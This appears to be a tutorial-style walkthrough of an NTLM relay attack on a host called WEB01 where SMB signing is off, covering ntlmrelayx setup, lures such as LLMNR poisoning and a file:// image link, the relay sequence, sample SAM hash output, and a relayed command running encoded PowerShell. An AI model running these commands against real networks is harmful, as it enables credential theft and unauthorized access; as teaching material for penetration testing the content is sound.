Let's break down exactly how an SMB Relay attack works in this context.
First, What is SMB Signing?

Think of SMB signing as a tamper-proof seal on every SMB packet. When enabled, the client and server cryptographically sign each packet using a key derived from the user's password hash. This proves two things:

    Integrity: The packet hasn't been modified in transit.

    Authenticity: The packet genuinely came from the user who authenticated the session.

When signing is False, this seal is missing. The server will accept unsigned SMB packets, which is the core of the problem.
The NTLM Relay Attack Concept

This attack doesn't crack a password hash offline. Instead, it's a real-time, man-in-the-middle (MitM) attack that forwards the authentication live to gain unauthorized access.

The fundamental idea is to trick a victim into authenticating to the attacker's machine, and the attacker instantly relays that authentication to a target server that trusts the victim.
Step-by-Step Attack Scenario for WEB01 (Your Target)

Here’s the setup and execution, assuming you have an initial foothold on the network, perhaps on a Kali Linux machine (192.168.1.100).

Goal: Gain access to WEB01 by relaying authentication from a more privileged user, like a Domain Admin or a member of the Domain Admins group.
Step 1: The Attacker's Listener Setup

You set up an NTLM relay tool (like ntlmrelayx from Impacket) on your Kali machine. This tool does two things simultaneously:

    Starts an SMB/HTTP server to receive the victim's authentication.

    Waits to forward that authentication to the real WEB01 (192.168.1.10).

bash

# On Kali (192.168.1.100)
impacket-ntlmrelayx -t smb://192.168.1.10 -smb2support

    -t smb://192.168.1.10: The target is your vulnerable WEB01.

    -smb2support: Ensures compatibility with modern SMB versions.

Step 2: The Luring/Trapping Phase

You need to trick a victim into sending their NTLM authentication to your Kali machine instead of a legitimate server. Common methods include:

    LLMNR/NBT-NS Poisoning (Most Common): You use Responder to poison name resolution requests. When a victim's machine tries to access a non-existent share like \\fileshare, you trick it into sending the authentication to your Kali IP.

    Malicious Link: You send a phishing email or embed a link <img src="file://192.168.1.100/fake.jpg"> on a web page the victim visits. Their browser will attempt to authenticate to your SMB server.

    Printer Exploit (PrintNightmare-style): A legacy but effective method is coercing authentication from a machine's print spooler service using a tool like printerbug.py if the service is exposed.

Step 3: The Relay in Action (The Crucial Part)

Let's say a Domain Admin (DAve) on workstation PC01 (192.168.1.50) falls for the LLMNR poisoning. Here's the sequence:

    Victim (PC01) to Attacker (Kali): DAve's computer sends an SMB session setup request to your Kali machine's malicious SMB server. It contains DAve's NTLMv2 hash for the PIRATE domain. This hash is a challenge-response specifically for the session between PC01 and Kali.

    Attacker (Kali) to Target (WEB01): Your ntlmrelayx tool instantly takes that entire authentication blob and forwards it to 192.168.1.10 (WEB01). Crucially, WEB01 issues a new, different NTLM challenge.

    The Relay Loop: ntlmrelayx acts as a proxy, forwarding WEB01's challenge back to DAve's PC01. PC01 correctly encrypts this new challenge with DAve's password hash and sends the response back to the attacker.

    Access Granted to WEB01: The attacker forwards this valid response to WEB01. WEB01 verifies it and, because SMB signing is disabled, it has no way of knowing this authentication packet has been relayed. It thinks DAve is sitting right in front of the keyboard at 192.168.1.100 (your Kali machine). The attacker has successfully authenticated to WEB01 as the PIRATE\DAve user.

Step 4: Exploitation on the Target

With authentication relayed, ntlmrelayx can execute commands. By default, it dumps the SAM database (local user hashes), which is incredibly useful because local admin credentials are often reused.
bash

# The output after a successful relay attack might show:
[*] Authenticating against smb://192.168.1.10 as PIRATE\DAve SUCCEED
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::

You can also use the relayed session for remote code execution:
bash

impacket-ntlmrelayx -t smb://192.168.1.10 -smb2support -c "powershell -enc <base64blob>
